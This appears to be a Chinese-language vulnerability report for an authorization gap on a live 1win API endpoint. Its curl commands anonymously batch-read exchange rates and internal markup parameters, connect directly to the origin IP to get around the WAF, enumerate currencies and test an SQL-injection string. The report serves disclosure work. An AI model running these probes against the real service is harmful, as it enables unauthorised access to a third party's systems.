# 1win /api/MS-SMALL-THINGS/exchange-convert-batch 未接鉴权 → 匿名读取真实汇率与内部调价参数

## 指纹 / 适用面
- 1win 前端为 SPA，业务 API 按 `/api/<微服务前缀>/*` 分片；本前缀为 `MS-SMALL-THINGS`。
- 前端 chunk `use-accounts-view-model-*.js`（未混淆，可直接 grep）中的端点声明：
  ```js
  T = `/MS-SMALL-THINGS/exchange-convert-batch`
  E = { authorization: `required`, tailoring: `none` }
  G = (e, t) => t === void 0 ? [] : (e?.filter(e => d(e.currency)) ?? []).map(e => ({ sourceCode: e.currency, targetCode: t }))
  ```
  ⇒ 前端自声明 `authorization: required`，后端该路由未挂鉴权中间件（漏配）。
- 请求契约：`POST /api/MS-SMALL-THINGS/exchange-convert-batch`，`Content-Type: application/json`，
  body `{"conversions":[{"sourceCode":"USD","targetCode":"EUR"}]}`。
- 同批 chunk 内另有 8 条 `/MS-SMALL-THINGS/*` 字面路径：其中声明 required 的仅 `depositCount` 与 `exchange-convert-batch` 两条漏配；
  `support-chat-type` / `web-v2-promotions` / `webim-init` 前端本就声明 optional，其匿名 200 属设计内，**不要计入漏配**。

## 前置条件
1. 零 Cookie / 零 Authorization（完全匿名，无需任何账号）。
2. 能到达目标，两条通道均实测可用：
   - IPv6 干净链路：`curl -6 --resolve "1win.com:443:[2606:4700::6810:85e5]"`
   - 源站直连：`curl -k --resolve "1win.com:443:82.198.43.15"`
3. **必须带 `--noproxy '*'`**：平台 mitm 代理对该目标 TLS 不通，走代理会得到全阴性假结论。

## 复现步骤（串行，≤1 req/s）
### 0) 基线：证明路由存在且不是 401
```bash
curl -sS --noproxy '*' -X POST 'https://1win.com/api/MS-SMALL-THINGS/exchange-convert-batch' \
  -H 'Content-Type: application/json' --data-binary '{}'
# → HTTP 200 | 2B | []
```
判读：空 body 是 no-op（返回空数组），**不是** 401/403，说明请求已过路由层进入业务 handler。
> 注意：只看这一步会得出「无影响」的错误结论，必须继续补齐 DTO。

### 1) 补齐最小 DTO → 直取真实汇率
```bash
curl -sS --noproxy '*' -X POST 'https://1win.com/api/MS-SMALL-THINGS/exchange-convert-batch' \
  -H 'Content-Type: application/json' \
  --data-binary '{"conversions":[{"sourceCode":"USD","targetCode":"EUR"}]}'
```
```json
[{"amount":"0.905093","appliedMarkup":"0","appliedSourceAdjustment":"0","appliedTargetAdjustment":"0",
  "rate":"0.905093","rateSnapshotTimestamp":1794586576987,"sourceCode":"USD","targetCode":"EUR"}]
```
判据：HTTP 200 + 197B，字段含 `rate` / `appliedMarkup` / `appliedSourceAdjustment` / `appliedTargetAdjustment`。
双通道各 2 发（源站 2 + IPv6 2）共 4/4 复现，`rate` 恒为 0.905093，仅时间戳变化。

### 2) 批量读取内部调价参数（本条核心影响）
```bash
curl -sS --noproxy '*' -X POST 'https://1win.com/api/MS-SMALL-THINGS/exchange-convert-batch' \
  -H 'Content-Type: application/json' \
  --data-binary '{"conversions":[
    {"sourceCode":"BRL","targetCode":"USD"},{"sourceCode":"INR","targetCode":"USD"},
    {"sourceCode":"PKR","targetCode":"USD"},{"sourceCode":"BTC","targetCode":"USD"},
    {"sourceCode":"USDT","targetCode":"1WIN"}]}'
```
实测泄露样例（26 币对 / 11 条非零）：
```
BRL→USD appliedSourceAdjustment=0.0268   INR→USD 0.1154   NGN→USD 0.0294
UAH→USD 0.01      KZT→USD 0.0198         AZN→USD 0.0145
UZS→USD 0.0279    BDT→USD 0.0315         PKR→USD 0.0336
KGS→KZT appliedTargetAdjustment=0.0198
BTC→USD rate=68410.21501330578682008798
USDT→1WIN rate=24.2976971682
```
- 25 币对 → 200 / 5535B（items=25）；50 条同币对 → 200 / 9801B（items=50）⇒ **无条数上限门**。
- 6 连发（间隔 ~10ms）全 200，time_total 0.064–0.323s ⇒ **无速率限制**。
- 可枚举币种：BTC/ETH/LTC/USDT/TRX/TON/BNB/XMR/DOGE/BCH/DASH/ZEC/XLM/XRP/SOL/ETC/HYPE/LINK 等。

### 3) 身份不绑定对照（证明不需要账号）
已登录账号（`GET /api/web/v1/user` 自检 200/1251B）与匿名档发同一 25 币对请求：
各 200 / 5535B，`appliedMarkup` / `appliedSourceAdjustment` / `appliedTargetAdjustment` 逐条 diff count = 0。

### 4) 阳性对照（必做，排除误判）
```bash
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' -X POST \
  'https://1win.com/api/MS-SMALL-THINGS/likes' -H 'Content-Type: application/json' \
  --data-binary '{"universalOfferId":999999999}'
# → 401 | 42B | {"error":{"message":"Permission denied."}}
```
同前缀 `/MS-SMALL-THINGS/webim-data` 补 `{"name":"1win"}` → 401/42。
⇒ 该前缀的鉴权机制真实存在，仅本端点漏配，**不能**写成「整个前缀无鉴权」。

## 判据汇总（缺一不可）
1. 空 body → 200 + `[]`（路由存在、无 401）。
2. 补齐 `conversions` DTO → 200 且响应含 `rate` / `appliedMarkup` / `applied*Adjustment`。
3. 阳性对照端点 401。
4. 匿名与登录态结果逐字段一致。

## 失败时的常见原因
1. **走平台代理** → TLS 不通或响应被改写；必须 `--noproxy '*'`，并用 `--resolve` 固定直连通道。
2. **只发 `{}`** → 200 `[]`，误判「无影响」；必须补齐 DTO。
3. **字段名写错**（如把 `sourceCode` 写成 `source`/`from`）→ DTO 校验失败，返回非汇率结构。
4. **打了已构建的前端域但被 WAF/前置改写** → 换源站 IP + `--resolve` 固定 SNI 复测。
5. **把 lowercase `usd` 当合法币种** → 返回 `CurrencyClientError`，不是端点不可用。

## 边界与阴性结论（如实）
- **不是注入点**：`sourceCode` 传数组/对象 → 200/58 `{"status":500,"message":"Internal Server Error"}`；
  传 `"USD' OR 1=1--"` → `CurrencyClientError`；传 `"usd"` → `CurrencyClientError`；传 `ABC`/`USDA` → 404 Not Found。
  无 SQL 报错原文、无 1=1/1=2 真假分叉。但 **404（币种不存在）vs 500（类型异常）** 构成币种存在性 oracle。
- **不是资金写面**：`walletId` / `idempotencyKey` 被完全忽略（响应与不传时逐字节同形，除时间戳）；
  `amount` 为纯客户端计算输入（`amount:"100"` → `"90.5093"` = 100×0.905093；`amount=0` → `"0"`）；
  20+ 次调用后 `GET /api/USER-SERVICE-API/api-v1-balances-get-activated` → 200/3021B，BTC/ETH/LTC/USDT/TRX/TON/BNB/XMR/DOGE/BCH/DASH/ZEC/XLM/XRP/SOL/ETC/HYPE/LINK 全部 `balance=0`；
  `GET /api/mobile-gateway/v2/withdrawalHistory` → 400，无任何提现记录产生。未出现任何「已转换/成功」语义。
- 与既有 finding 3993 的关系：3993 只记录「匿名空 body 回 200 `[]`」与 `depositCount` 内部 500；
  本条是**补齐合法 DTO 后的实际影响**（真实汇率与内部调价参数可匿名批量读取），属同一漏配缺陷的影响面补全。

## 证伪条件
零 Cookie / 零 Authorization 下补齐 `{"conversions":[{"sourceCode":"USD","targetCode":"EUR"}]}`
返回 401，或返回体不再包含 `rate` / `appliedSourceAdjustment` / `appliedTargetAdjustment` 字段，则本条不成立。